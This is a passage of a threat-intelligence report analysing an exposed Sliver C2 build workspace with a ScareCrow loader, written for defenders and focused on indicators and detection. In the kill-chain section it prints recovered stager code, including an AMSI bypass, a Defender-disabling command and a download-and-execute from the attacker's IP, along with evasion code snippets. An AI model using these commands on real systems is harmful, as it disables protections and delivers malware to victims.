---
title: "Open Directory Exposure: Sliver with ScareCrow Loader (45.94.31.220)"
date: '2026-03-01'
last_updated: '2026-12-02'
revisions:
  - date: '2026-12-02'
    note: "I recalibrated the cybercrime threat-category confidence in the summary, the threat actor assessment and the confidence summary from HIGH 80 percent to MODERATE 75 percent: where the toolkit was hosted and which dynamic-DNS service it used no longer count as evidence, and the competing-hypothesis shares are rebalanced. The distinct-actor judgment is set to 70 percent to sit inside the MODERATE band."
detection_page: /hunting-detections/sliver-open-directory-detections/
ioc_feed: /ioc-feeds/sliver-open-directory/
detection_sections:
  - label: "YARA Rules"
    anchor: "#yara-rules"
  - label: "Sigma Rules"
    anchor: "#sigma-rules"
  - label: "Suricata Signatures"
    anchor: "#suricata-signatures"
ioc_highlights:
  - value: "45[.]94[.]31[.]220"
    note: "Sliver C2 open directory"
  - value: "mailuxe[.]net"
    note: "Sliver C2 beacon endpoint"
  - value: "e2ad6f8202994058cc987cc971698238c2dc63a951dd1e43063cc9b8b138713b"
    note: "OneDriveSync.exe: ScareCrow Sliver"
layout: post
permalink: /reports/sliver-open-directory/
thumbnail: /assets/images/cards/sliver-open-directory.png
category: "C2 Framework"
hide: true
description: "A complete Sliver C2 build workspace exposed at 45.94.31.220 on bulletproof hosting, discovered approximately 6.75 hours after an automated build pipeline completed. The workspace contains a ScareCrow-wrapped Sliver implant with 15 layered EDR evasion techniques, custom evasion module source code, and an unencrypted fraudulent VMware code-signing certificate, recovered before confirmed victim deployment."
stix_bundle: /stix/sliver-open-directory.json
---

**Campaign Identifier:** WebServer-Compromise-Kit-45[.]94[.]31[.]220<br>
**Last Updated:** December 2, 2026<br>
**Threat Level:** MEDIUM

> **Risk vs. Campaign Threat Level:** The toolkit analyzed in this report scores **7.8/10 (HIGH)** based on its evasion depth, C2 resilience, and post-compromise capability. However, the overall campaign threat level is rated **MEDIUM** because the C2 infrastructure was offline at analysis time, no confirmed victims were identified, and the single-server architecture represents a significant operational fragility. If the infrastructure is re-established, the threat level should be reassessed to HIGH.

---

## BLUF (Bottom Line Up Front)
{: .hl-tier-1}
{: .hl-tab-overview}

An exposed open directory at `45[.]94[.]31[.]220`, hosted on bulletproof infrastructure operated by 1337 Services GmbH (AS210558), yielded a complete attacker build workspace containing 270 files, 69 subdirectories, and 144 MB of offensive tooling. The workspace includes a fully operational Sliver C2 implant wrapped in a ScareCrow loader with 15 layered EDR evasion techniques, custom source code for five evasion modules, a fraudulent VMware code-signing certificate with its unencrypted private key, and a Sliver beacon generation command revealing complete C2 configuration. The toolkit was built on 2026-02-14 at 15:01 UTC and discovered approximately 6.75 hours later, likely before successful victim deployment.

I categorize this as cybercrime at MODERATE confidence, around 75 percent, on the behaviour of the toolkit and not on where it was hosted or which dynamic-DNS service it used, and designate the operator **<a href="/actors/UTA-2026-001/">UTA-2026-001</a>** *(an internal tracking label used by The Hunters Ledger, see Section 6)*.

**Threat Level:** MEDIUM, C2 infrastructure offline at analysis time; no confirmed victims; automated build pipeline means functionally equivalent beacons can be regenerated in approximately 8 minutes.
The intelligence here is descriptive, covering what was built, and explanatory, covering how the evasion works. Anticipatory intelligence is a documented gap, because actual victim deployment and targeting remain unconfirmed.

> This assessment is based on: direct analysis of recovered build artifacts (build.log, source code, compiled binaries), static analysis, behavioral sandbox analysis, and memory forensics. Confidence levels throughout distinguish confirmed findings from analytical judgments.

> **Key caveat:** File hashes for the primary samples are specific to the 2026-02-14 build. The automated build pipeline can regenerate polymorphically distinct but functionally identical beacons in approximately 8 minutes. Certificate-based and behavioral IOCs are more durable than hash-based atomic indicators.

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/sliver-open-directory/opendirectory.png" | relative_url }}" alt="Open directory listing at 45[.]94[.]31[.]220 port 8080 showing indexed files tagged with malware and exploit classifications by a third-party scanner">
  <figcaption><em>Figure 1: The exposed open directory at 45[.]94[.]31[.]220:8080, already indexed and classified by a third-party open directory scanner before this analysis began. Note malware/exploit classifications applied to ScareCrow, Donut, and source modules visible in the listing.</em></figcaption>
</figure>

---

## 1. Executive Summary
{: .hl-tier-1}
{: .hl-tab-overview}

### The Threat in Clear Terms

On 2026-02-14, a threat actor operating from a bulletproof VPS at `45[.]94[.]31[.]220` ran an automated build pipeline that produced a fully operational Sliver C2 implant wrapped inside a ScareCrow Go loader with 15 distinct EDR evasion techniques. Six hours and forty-five minutes later, the entire build workspace (including source code, build logs, compiled binaries, and an unencrypted private signing key) was indexed by an open-directory scanner [Hunt.io](https://hunt.io/). I cover the resulting intelligence below.

What defenders gained from this exposure is implementation-level understanding of the attacker's complete toolchain, not just binary artifacts but the source code, build logic, C2 configuration, and operational records that drive detection, hunting and attribution. That depth of pre-deployment intelligence is rare, and it enables defensive action that would otherwise require a full incident response engagement.

What the attacker built is a four-stage kill chain, PowerShell stager to ScareCrow-wrapped loader to Donut shellcode bootstrap to Sliver C2 beacon, designed to defeat endpoint detection at every layer. The loader targets `C:\Windows\System32\sihost.exe` for process hollowing (per build.log; the injection target was not live-confirmed in dynamic analysis) and beacons to `mailuxe[.]net:443`, `mailmassange[.]duckdns[.]org:443`, and `mailuxe[.]net:8443` using mutual TLS with an effective 90 to 510 second callback window (300-second base, 70% jitter) and a 2027-12-31 killswitch.

Defenders can act now on the certificate serial `659EEB5AA4A489FB238993AF259D23F057F6D6D6`, the SysWhispers3 hash seed `0x9DEA8D94`, the hardcoded PEB spoofing string `MicrosoftEdgeUpdate.exe --update-check --silent`, and the behavioral five-step process ghosting sequence. All four are detectable artifacts that survive polymorphic rebuilds.

### Risk Rating


| Risk Factor                    | Score      | Justification                                                                                                                                                         |
| ------------------------------ | ---------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **EDR Bypass Capability**      | 9/10       | HalosGate indirect syscalls bypass usermode hook telemetry; ETW patching blinds ETW-consuming EDRs; sleep masking eliminates memory signatures during dormancy        |
| **C2 Resilience**              | 8/10       | Three-endpoint random selection (primary, backup, fallback); mTLS channel; 70% jitter; 100 failure tolerance before self-termination; 2027 killswitch                 |
| **Detection Difficulty**       | 8/10       | Polymorphic builds; process hollowing into trusted Windows binary; PPID spoofing; call stack spoofing; fraudulent code signing; no persistence in loader              |
| **Post-Compromise Capability** | 8/10       | Full Sliver beacon: lateral movement, pivoting, credential access, file exfiltration, execution, operator-driven post-C2 establishment                               |
| **Infrastructure Risk**        | 6/10       | Bulletproof hosting (1337 Services GmbH / AS210558) with near-zero abuse response; C2 offline at analysis time reduces immediate threat                               |
| **Rebuild Velocity**           | 8/10       | Automated 5-phase build pipeline produces functionally equivalent beacon with new hashes in ~8 minutes; certificate serial is the only durable binary-level indicator |
| **OVERALL RISK**               | **7.8/10** | **HIGH, 15-technique evasion stack with fully operational C2 capability; current MEDIUM threat level due to C2 offline and no confirmed victims**                   |


### Key Findings

1. **Complete attacker workspace exposed**: 270 files, 69 subdirectories, 144 MB including source code, build log, C2 configuration, compiled beacons, and an unencrypted RSA-2048 private signing key.
2. **15 EDR evasion techniques** active across the kill chain: 7 custom-implemented (SysWhispers3, call stack spoofing, process ghosting, Heaven's Gate, string obfuscation, VM checks, argument spoofing), 5 ScareCrow-delegated (PPID spoofing, ETW patching, AMSI patching, sleep masking, module stomping), 3 ScareCrow-native (entropy normalization, timestamp manipulation, code signing).
3. **Fraudulent VMware certificate with exposed private key**: Serial `659EEB5AA4A489FB238993AF259D23F057F6D6D6`; unencrypted `key.pem` means any third party who downloaded the key can sign arbitrary binaries with the VMware-impersonating identity.
4. **SysWhispers3 HalosGate indirect syscalls**: Six NT functions bypassed at the direct syscall level; EDRs relying solely on usermode ntdll hook telemetry are blind to process injection operations.
5. **Sliver C2 with three-endpoint resilience**: mTLS (mutual TLS, a two-way encryption and authentication protocol) beaconing to `mailuxe[.]net` and `mailmassange[.]duckdns[.]org`; random endpoint selection defeats single-domain blocking; 2027 killswitch indicates planned multi-year operation.
6. **Process hollowing into sihost.exe** (process hollowing is a technique where the malware hides itself inside a trusted Windows system process, making it invisible to detection tools): process hollowing as the active injection mode is DEFINITE (XZ config header mode byte 0x04, confirmed in dynamic analysis); the `sihost.exe` target process is MODERATE confidence (75%) from build.log, not confirmed in live analysis. sihost.exe is a trusted Shell Infrastructure Host, outbound connections from it to non-Microsoft addresses are anomalous and high-value hunt leads regardless of which process the actual runtime target proves to be.
7. **Bulletproof hosting confirmed**: 1337 Services GmbH co-founders linked to DOJ Operation Talent (Cracked[.]to/Nulled[.]to seizure); threat intelligence feeds flag AS210558 as presumptively malicious infrastructure.
8. **Build pipeline fingerprint survives rebuilds**: SysWhispers3 hash seed `0x9DEA8D94`, stub/implemented module architecture, and the `MicrosoftEdgeUpdate.exe` PEB spoofing string are compiled constants detectable across polymorphic builds.
9. **Stager-loader skill gap**: The stager uses one of the most widely detected AMSI bypass techniques alongside a loader with HalosGate indirect syscalls, a strong indicator of two-party development (access broker + custom toolkit builder).
10. **Pre-deployment discovery**: Infrastructure indexed approximately 6.75 hours after build completion, likely before confirmed victim compromise.

---

## 2. Sample and Artifact Inventory
{: .hl-tier-2}
{: .hl-tab-chain}

### Primary Analyzed Samples


| Filename             | SHA256                                                             | Size                        | Type                                  | Role                                                                                               |
| -------------------- | ------------------------------------------------------------------ | --------------------------- | ------------------------------------- | -------------------------------------------------------------------------------------------------- |
| **OneDriveSync.exe** | `e2ad6f8202994058cc987cc971698238c2dc63a951dd1e43063cc9b8b138713b` | 32,786,672 bytes (~31.3 MB) | PE64, signed (fraudulent VMware cert) | Primary beacon, ScareCrow-wrapped Sliver C2 implant; delivered via stager as `update.exe`         |
| **compressed.exe**   | `d94c74a6cd6629be66898eaab03ce0446f655689e28e08f0c166eaf4af9d04ea` | 15,869,168 bytes (~15.1 MB) | PE64, UPX 5.0.2 packed (LZMA,brute)   | Alternate delivery format, UPX-packed; unpacks to ~31.3 MB; same payload core as OneDriveSync.exe |


For OneDriveSync.exe the MD5 is `9559366a6f6874ad914e308a34903c77` and the SHA1 is `67bb390c2dad7ebd9e9f706a6f2ba42e4cbcbee7`.
For compressed.exe the MD5 is `f587753c0a46688af2ffea00573192e2` and the SHA1 is `8f27695dfd4f29e872c1661cdf225120182dd05b`.

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/sliver-open-directory/unpacked-compressed.png" | relative_url }}" alt="UPX-packed compressed.exe unpacking, showing LZMA compression and packed binary analysis">
  <figcaption><em>Figure 2: Static analysis of compressed.exe confirming UPX 5.0.2 (LZMA) packing. The packed binary is functionally equivalent to OneDriveSync.exe once unpacked.</em></figcaption>
</figure>

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/sliver-open-directory/original-files-name.png" | relative_url }}" alt="PE version information properties of OneDriveSync.exe showing the OriginalFilename field set to Excel.exe">
  <figcaption><em>Figure 3: PE version information for OneDriveSync.exe. The OriginalFilename field is set to Excel.exe, a build-time property embedded by ScareCrow during packaging. Triage tools and file property dialogs that read PE version info rather than the on-disk filename will display an Excel identity.</em></figcaption>
</figure>

### Additional Open Directory Artifacts


| Filename             | Approx. Size     | Role                                                                                                | Intelligence Value                                                                          |
| -------------------- | ---------------- | --------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------- |
| **Excel.exe**        | ~33 MB           | Second beacon, Microsoft Excel lure identity; same payload core, different social engineering skin | HIGH, parallel delivery vector; hash not recovered; C2 config may differ                   |
| **encoded.bin**      | 19,353,426 bytes | Pre-wrapper Sliver shellcode, raw shellcode before ScareCrow wrapping                              | HIGH, enables Sliver version and config extraction without full binary analysis            |
| **cert.pem**         | ~1 KB            | Fraudulent VMware, Inc. code-signing certificate (public cert)                                      | CRITICAL, certificate serial confirmed; all binaries from this pipeline identifiable       |
| **key.pem**          | ~1.7 KB          | PKCS#8 RSA private key, **unencrypted**                                                            | CRITICAL, third-party signing risk; anyone who downloaded this can sign binaries as VMware |
| **cert.pfx**         | ~3 KB            | Combined cert+key bundle (password-protected)                                                       | MODERATE, redundant given key.pem exposure                                                 |
| **stager.ps1**       | <1 KB            | PowerShell initial access delivery stager                                                           | CRITICAL, full source recovered; AMSI bypass + defender disable + download/exec            |
| **heavens_gate.bin** | 34 bytes         | Pre-assembled Heaven's Gate 32→64 transition stub, ready-to-inject binary shellcode                | HIGH, operational binary; direct injection artifact                                        |


### Source Code Modules


| Filename                                             | Size        | Implementation Status      | Function                                                                |
| ---------------------------------------------------- | ----------- | -------------------------- | ----------------------------------------------------------------------- |
| `syscalls.C` + `syscalls.h` + `syscalls-asm.x64.asm` | ~4 KB total | Fully implemented          | SysWhispers3 HalosGate indirect syscalls, 6 NT functions               |
| `stack_spoof.C`                                      | ~600 bytes  | Fully implemented          | Call stack spoofing, random return address overwrite                   |
| `string_obf.C`                                       | ~300 bytes  | Fully implemented          | XOR 0x42 runtime string decoding with stack-allocated buffers           |
| `vm_checks.C`                                        | ~300 bytes  | Fully implemented          | CPU core count and system uptime sandbox detection                      |
| `arg_spoof.C`                                        | ~500 bytes  | Fully implemented          | PEB CommandLine overwrite to MicrosoftEdgeUpdate identity               |
| `process_ghosting.c`                                 | ~2 KB       | Fully implemented          | Five-step process ghosting sequence (no SysWhispers3 coverage, gap)    |
| `heavens_gate.asm`                                   | 451 bytes   | Fully implemented          | NASM x86 far-return CS=0x23→0x33 transition                             |
| `module_stomp.C`                                     | ~100 bytes  | Stub, ScareCrow-delegated | Module stomping (implemented natively by ScareCrow)                     |
| `ppid_spoof.C`                                       | ~150 bytes  | Stub, ScareCrow-delegated | PPID spoofing (implemented natively by ScareCrow)                       |
| `sleep.mask.C`                                       | ~100 bytes  | Stub, ScareCrow-delegated | Sleep masking / shellcode encryption during dormancy                    |
| `etw_amsi_patch.c`                                   | 88 bytes    | Stub, ScareCrow-delegated | ETW patching + AMSI patching (implemented natively by ScareCrow)        |
| `build.log`                                          | ~3 KB       | Operational record         | Full build pipeline phases, C2 parameters, timestamps, injection target |
| `Sliver-command.txt`                                 | <1 KB       | Operational record         | Exact Sliver CLI beacon generation command with all configuration flags |


The stub/implemented split is not an incomplete build. It is the correct architectural pattern for ScareCrow integration, because ScareCrow provides the stub implementations at build time from its own codebase. The attacker's custom modules (syscalls.C, stack_spoof.C and the rest) extend ScareCrow with capabilities the stock tool does not have. This is a fully operational evasion stack.

> **Analyst note:** OneDriveSync.exe, Excel.exe, and compressed.exe all display the Excel icon on the filesystem, a social engineering detail that aids delivery through user-lure scenarios.

### Certificate IOCs


| Field                    | Value                                                                                               |
| ------------------------ | --------------------------------------------------------------------------------------------------- |
| **Subject CN**           | VMware, Inc. Code Signing                                                                           |
| **Subject Organization** | VMware, Inc.                                                                                        |
| **Subject Locality**     | Redmond, Washington, US (fraud indicator: VMware HQ is Palo Alto, CA; Redmond is Microsoft's city) |
| **Serial Number**        | `659EEB5AA4A489FB238993AF259D23F057F6D6D6`                                                          |
| **Issuer**               | Self-signed (issuer = subject)                                                                      |
| **Valid From / Until**   | 2026-02-14 15:01:32 UTC / 2027-02-14 15:01:32 UTC                                                   |
| **Key**                  | RSA 2048-bit; **unencrypted private key exposed in key.pem**                                        |
| **Subject Key Identifier** | `FAA285BD5632CC437D5E694588818 21E29485BF`, durable IOC; persists if the certificate is re-issued from the same RSA key pair; survives serial number regeneration |
| **CA:TRUE flag**         | Present, scripted openssl generation indicator; legitimate code-signing certs never carry CA:TRUE  |


There is a third-party signing risk here. Anyone who downloaded `key.pem` from the open directory before it was taken down can sign arbitrary binaries with the `VMware, Inc. Code Signing` identity. That means the certificate serial `659EEB5AA4A489FB238993AF259D23F057F6D6D6` may appear on binaries that did not originate from <a href="/actors/UTA-2026-001/">UTA-2026-001</a>, creating potential false positives in any investigation that assumes every artifact carrying this serial shares a single origin.

---

## 3. Kill Chain Analysis
{: .hl-tier-3}
{: .hl-tab-chain}

The kill chain runs through four stages from delivery to C2 establishment. Because the C2 infrastructure was offline during dynamic analysis, Stages 5-6 are reconstructed from build artifacts and behavioral analysis rather than live observation. Each stage is presented chronologically with available defender telemetry.

### Stage 0: Attacker Build Pipeline (Pre-Victim)

On 2026-02-14 at 15:01:23 UTC, the attacker's automated build pipeline executed on `45[.]94[.]31[.]220` in the working directory `/var/tmp/.cache-1f6a38a2-1771081283`. Five sequential phases ran over approximately eight minutes:

- **Phase 1 (15:01:23):** Installed Go 1.24.2; cloned and built ScareCrow, Donut, and SysWhispers3 from public repositories.
- **Phase 2 (15:01:32):** Generated the fraudulent RSA-2048 VMware code-signing certificate via scripted `openssl req -x509`. Certificate's `Valid From` timestamp (15:01:32) is 9 seconds after build start, a build timeline artifact.
- **Phase 3 (15:01:32):** Compiled 15 evasion modules (7 custom C/ASM, 5 stubs for ScareCrow delegation, 3 ScareCrow-native).
- **Phase 4 (15:01:32-15:08:34):** Called the Sliver C2 server to generate 19,353,426 bytes of raw shellcode. Shellcode generation took approximately 7 minutes.
- **Phase 5 (15:08:34+):** Applied ScareCrow polymorphic obfuscation (2,558 sequential encrypted chunks) and signed the output with the fraudulent cert. Output: `OneDriveSync.exe` (~33 MB) hosted at `hxxp[:]//45[.]94[.]31[.]220:8000/`.

**Sliver beacon configuration (from Sliver-command.txt and build.log):**

```
C2 endpoints:   mailuxe[.]net:443, mailmassange[.]duckdns[.]org:443, mailuxe[.]net:8443
Selection:      Random (--strategy r)
Beacon name:    OneDriveSync
Injection:      C:\Windows\System32\sihost.exe
Callback:       300–900 seconds (70% jitter → effective 90–510 seconds)
Poll timeout:   900 seconds (max wait for server response per attempt)
Max failures:   100
Reconnect:      120 seconds
Killswitch:     2027-12-31 23:59:59
Canary:         intezer.com
```

The defender opportunity is that the single-server architecture concentrates build server, C2 server, and payload delivery server on one IP. Blocking `45[.]94[.]31[.]220` (and monitoring `mailuxe[.]net` and `mailmassange[.]duckdns[.]org`) addresses multiple kill chain stages with one network control. The open directory scanner at port 8080 had already tagged ScareCrow, Donut, and the source modules with malware and exploit classifications before this analysis began, which shows the value of continuous internet surface monitoring.

---

### Stage 1: Initial Access: stager.ps1

> **Plain language:** The attacker's first move is to run a short script on the victim's computer that disables Windows security tools, downloads the main malicious program from the attacker's server, and quietly launches it. This script is the "delivery mechanism", it prepares the ground before the real malware runs.

**What happens on the victim system:**

The victim executes `stager.ps1` through an undetermined delivery mechanism. No delivery artifact was recovered from the open directory. The stager performs three sequential actions:

**Action 1, AMSI Bypass:**

```powershell
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    .GetField('[a]msiInitFailed','NonPublic,Static').SetValue($null,$true)
```

Uses .NET reflection to set `amsiInitFailed` to `true` in the PowerShell runtime assembly. This causes AMSI to report initialization failure, disabling content scanning for the session. This is one of the most widely detected AMSI bypass techniques in existence. Its presence alongside the custom ScareCrow loader strongly suggests two different authors, a readily-available stager template and a custom-developed loader.

**Action 2, Windows Defender Disable (admin-conditional):**

```powershell
[t]ry{Set-MpPreference -DisableRealtimeMonitoring $true}catch{}
```

Silent failure if insufficient privileges. If successful, triggers Windows Event ID 5001 in the Defender Operational log.

**Action 3, Payload Download and Execute:**

```powershell
$url="hxxp://45[.]94[.]31[.]220:8000/OneDriveSync.exe"
$p="$env:TEMP\update.exe"
([N]ew-Object Net.WebClient).DownloadFile($url,$p)
[S]tart-Process $p -WindowStyle Hidden
```

Downloads `OneDriveSync.exe` over unencrypted HTTP from port 8000. Writes to `%TEMP%\update.exe`. Executes hidden. The beacon lands on disk at this stage, a recoverable forensic artifact.

**Defender telemetry at Stage 1:**

- Sysmon EID 1: `powershell.exe` process creation
- Sysmon EID 3: outbound connection from `powershell.exe` to `45[.]94[.]31[.]220:8000`
- Sysmon EID 11: `powershell.exe` creating `update.exe` in `%TEMP%`
- PowerShell Script Block Logging (EID 4104): full stager content captured, including `amsiInitFailed` string
- Windows Defender EID 5001 (if admin-level execution)

---

### Stage 2: Pre-Execution Checks: vm_checks.C

> **Plain language:** Once running, the loader program begins building the final malicious payload in memory, assembling thousands of small pieces into a complete program without ever writing it to the hard drive. This is specifically designed to avoid antivirus and security tools that look for suspicious files on disk.

`update.exe` starts and immediately runs two sandbox/VM detection checks before any other action:

The first check is CPU core count. `GetSystemInfo()` returns, and if `dwNumberOfProcessors < 2` the binary exits silently.

The second check is system uptime. `GetTickCount()` is resolved dynamically at runtime and so is absent from the PE import table, and if it returns less than 600,000 ms (10 minutes) the binary exits silently.

The third check is the canary domain. The embedded Sliver canary `intezer.com` performs a network-level check, and if DNS resolution produces responses consistent with Intezer's sandbox infrastructure the beacon aborts.

`GetTickCount` being absent from the import table defeats static import-table-based detection signatures for that specific function. The canary mechanism is the more targeted of the three, because it names a specific analysis platform rather than relying on generic environment thresholds.

---

### Stage 3: Runtime String Decoding: string_obf.C

> **Plain language:** Throughout execution, the loader decodes hidden text strings on the fly using a simple scrambling technique. This keeps C2 server addresses, file paths, API names, and the injection target name invisible to security tools that scan programs for suspicious text. The strings only exist in readable form for a fraction of a second during execution.

Throughout execution, XOR-encoded strings are decoded on-demand:

```c
char* DecodeString(const char* enc, size_t len) {
    char* dec = (char*)_alloca(len + 1);
    for(size_t i = 0; i < len; i++) dec[i] = enc[i] ^ 0x42;
    dec[len] = '\0';
    return dec;
}
```

Key `0x42` (ASCII 'B'). Decoded buffers are stack-allocated via `_alloca()`, automatic cleanup on function return, no heap artifacts. This keeps C2 domain names, registry paths, API names, and the injection target (`sihost.exe`) out of static string analysis tools.

The XOR key `0x42` is trivially reversible by any analyst or by automated string extraction. Its value is against automated pipeline scanners, not against dedicated analysts. The `_alloca` stack allocation is the more deliberate forensic-evasion choice, because heap-based memory forensics will not recover decoded strings, only stack-based forensics during active function execution will.

---

### Stage 4: Process Masquerading

> **Plain language:** The implant hides inside a legitimate Windows process so it appears to belong there.

Two operations disguise the loader's identity before injection:

PPID spoofing is delegated to ScareCrow. `update.exe` is created with a spoofed parent PID using `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`, so it appears as a child of a legitimate Windows process (likely `explorer.exe` or `svchost.exe`) rather than of PowerShell. I hold that DEFINITE, because the hollowed target does not appear in behavioural descendant tracking or in memory-forensic process-tree reconstruction.

**Argument Spoofing (arg_spoof.C):**

```c
PPEB pPeb = (PPEB)__readgsqword(0x60);
WCHAR fakeArgs[] = L"MicrosoftEdgeUpdate.exe --update-check --silent";
memcpy(pPeb->ProcessParameters->CommandLine.Buffer, fakeArgs, cmdLineLen);
```

Overwrites the PEB CommandLine field directly. Task Manager, Sysmon EID 1, and EDR process trees display the spoofed Microsoft Edge updater identity. The binary on disk remains `update.exe`, but the in-memory process appears to be a legitimate Microsoft component.

The hardcoded string `MicrosoftEdgeUpdate.exe --update-check --silent` is a fixed detection opportunity, because every binary from this build pipeline presents the same fake identity. To catch it, compare the claimed process path against the actual on-disk binary path; a mismatch between `MicrosoftEdgeUpdate.exe` and `%TEMP%\update.exe` is a high-confidence indicator. PPID spoofing is detectable via process creation monitoring that captures the actual `lpAttributeList` parent specification at `CreateProcess` time, and kernel-level EDRs see through it.

---

### Stage 5: Shellcode Staging and Injection (ScareCrow Loader Core)

> **Plain language:** An open-source tool bridges the loader to the final implant, running it entirely in memory without touching the hard drive.

This is the most technically complex stage. Interactive debugging and static disassembly characterize it as a two-stage injection architecture.

**Sub-stage 5a, ScareCrow Polymorphic Loader:**

The loader function (61 KB, 2,558 sequential call instructions) decodes Sliver shellcode from encrypted chunks embedded inline in the binary. Each call passes a ~451-byte encrypted blob to the per-chunk decoder. The XOR key `0x42` appears at offset `0x58de8f`. Decoded output is assembled into a contiguous buffer.

**Sub-stage 5b, XZ Config Header Mode Dispatch:**

The ScareCrow loader uses byte 7 of the XZ stream header as an injection mode selector. Go build metadata embedded in the binary confirms the `ulikunitz/xz` library is the XZ parsing dependency, directly linking the loader's XZ handling to its open-source origin. Confirmed by dynamic analysis:

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/sliver-open-directory/githublink.png" | relative_url }}" alt="Go build metadata extracted from OneDriveSync.exe showing the ulikunitz/xz GitHub library reference embedded in the binary">
  <figcaption><em>Figure 4: Go build metadata embedded in OneDriveSync.exe referencing the ulikunitz/xz library, the open-source XZ parsing dependency used by the ScareCrow loader to read the XZ stream header that controls injection mode selection.</em></figcaption>
</figure>

```
XZ header at 0xC000708000:
Bytes 0-5:  FD 37 7A 58 5A 00   (XZ magic)
Byte  6:    00                   (Stream flags)
Byte  7:    04                   (MODE BYTE = 0x04 = PROCESS HOLLOWING)
Bytes 8-11: E6 D6 B4 46          (CRC32 — valid)
```

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/sliver-open-directory/xz-stream-header-parser.png" | relative_url }}" alt="Interactive debugger view showing XZ stream header byte 7 (0x04) identified as the process hollowing mode selector in the ScareCrow loader">
  <figcaption><em>Figure 5: Debugger session confirming XZ header byte 7 = 0x04 (process hollowing), the mode dispatch mechanism that selects the active injection technique from the ScareCrow loader's built-in injection table.</em></figcaption>
</figure>

Mode dispatch table at BSS base `0x231BC40`:

- `0x00` = self-injection
- `0x01` = remote thread
- `0x04` = **process hollowing** (ACTIVE, DEFINITE)
- `0x0a` = module stomping

**Sub-stage 5c, Donut Shellcode Execution:**

> **Plain language:** Donut is an open-source tool that wraps a normal Windows program into a format that can run entirely inside computer memory without touching the hard drive. Here it acts as the bridge between the loader and the final Sliver implant, decompressing and launching the payload invisibly inside a legitimate Windows process.

An 18.4 MB anonymous private memory region (VadS, ERW→ER post-write) is allocated. The Sliver shellcode, wrapped in a Donut bootstrap, is written and executed. Dynamic analysis confirmed:

- RIP at allocation base + 0x59 (Donut VEH bootstrap entry)
- First bytes at RIP: `0x9A` (intentionally invalid CALLF opcode). Donut uses a Vectored Exception Handler to catch the `#UD` exception and redirect execution. This is an anti-analysis technique.

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/sliver-open-directory/donut-vad-info.png" | relative_url }}" alt="Memory forensics tool VAD information output showing the 18.4 MB anonymous VadS region with ERW to ER permission transition, confirming Donut shellcode staging region in the OneDriveSync.exe process">
  <figcaption><em>Figure 6: Memory forensics tool VAD region details for the Donut staging allocation, the ERW→ER permission transition (write-then-execute) and VadS (anonymous private) type are the definitive indicators of shellcode injection rather than a mapped file or image section.</em></figcaption>
</figure>

The Donut instance at `base+0x200` contains:

- AES-128 master key (offset +0x00): `19 72 1F E6 E3 B0 CF 0C 32 0B 93 E0 C2 BE 91 1A`
- AES-128 nonce/counter (offset +0x10): `EA 2A 1C 5A 8D E1 33 7B DA 31 47 65 40 51 D0 89`
- Encrypted content from offset +0x1350: Sliver PE (AES-128-CTR encrypted)

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/sliver-open-directory/veh-trap.png" | relative_url }}" alt="Debugger view of the Donut VEH bootstrap trap showing the 0x9A invalid CALLF opcode at the Donut entry point and the Vectored Exception Handler catching the resulting illegal instruction exception">
  <figcaption><em>Figure 7: Debugger capture of the Donut VEH bootstrap trap, the intentionally invalid 0x9A (CALLF) opcode at RIP triggers an Illegal Instruction (#UD) exception that the Vectored Exception Handler catches and redirects into the Donut decryption and execution path. This is a deliberate anti-analysis technique.</em></figcaption>
</figure>

The C2 IP and port are embedded inside the AES-encrypted Donut section, not recovered during dynamic analysis (C2 was offline before the beacon established a connection). Offline decryption using the recovered key/nonce is feasible via memory forensics tool extraction.

**Sub-stage 5d, Process Hollowing of sihost.exe:**

The Donut bootstrap decompresses and reflectively loads the Sliver PE in memory. Sliver then performs process hollowing of the target process. Build log confirms intended target: `C:\Windows\System32\sihost.exe`.

Evidence for process hollowing having occurred:

- `STATUS_CONFLICTING_ADDRESSES` (C0000018) in debugger: attempted allocation at target process base address
- `SetEvent` and `RtlCopyMemory` in Donut call stack: hallmarks of suspended process + image write
- Hollow target invisible in behavioral sandbox descendant tracking: PPID spoofing confirmed (DEFINITE)
- Zero child processes attributed to OneDriveSync.exe in memory forensics process-tree reconstruction

The three-layer injection, ScareCrow to Donut to Sliver, means defenders face three distinct decryption and deobfuscation layers before reaching usable intelligence about the C2 configuration. The AES-128-CTR key material recovered from dynamic analysis provides a path to offline decryption of the Donut instance, which enables Sliver C2 IP recovery without needing a live C2 server.

---

### Stage 6: C2 Beacon Operation (Sliver Implant in sihost.exe)

> **Plain language:** Once established, the Sliver implant "phones home" to the attacker's server at regular intervals to receive instructions. The communication is encrypted and timed to look like normal background network traffic, making it difficult to distinguish from legitimate activity without specific behavioral detection.

The C2 infrastructure is confirmed offline as of 2026-02-27. Three independent data sources agree, with no TCP SYN observed during behavioral sandbox analysis, no external connections, and network-connection enumeration in memory forensics showing zero results.

**Configured beacon behavior (from build artifacts, not live observation):**


| Parameter          | Value                                                       |
| ------------------ | ----------------------------------------------------------- |
| Primary C2         | `mailuxe[.]net:443` (HTTPS/mTLS)                              |
| Backup C2          | `mailmassange[.]duckdns[.]org:443` (HTTPS/mTLS)                 |
| Fallback C2        | `mailuxe[.]net:8443` (HTTPS/mTLS)                             |
| Selection          | Random, blocking one endpoint does not disrupt beaconing   |
| Callback interval  | 300-900 seconds base; 70% jitter (effective 90-510 seconds) |
| Failure tolerance  | 100 consecutive failures before self-termination            |
| Poll timeout       | 900 seconds (maximum wait for C2 server response per callback attempt) |
| Reconnect interval | 120 seconds between attempts                                |
| Killswitch         | 2027-12-31 23:59:59                                         |


<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/sliver-open-directory/fallback-config-blob.png" | relative_url }}" alt="Memory view of the Sliver C2 fallback configuration blob recovered during dynamic analysis, showing the C2 endpoint and beacon configuration data">
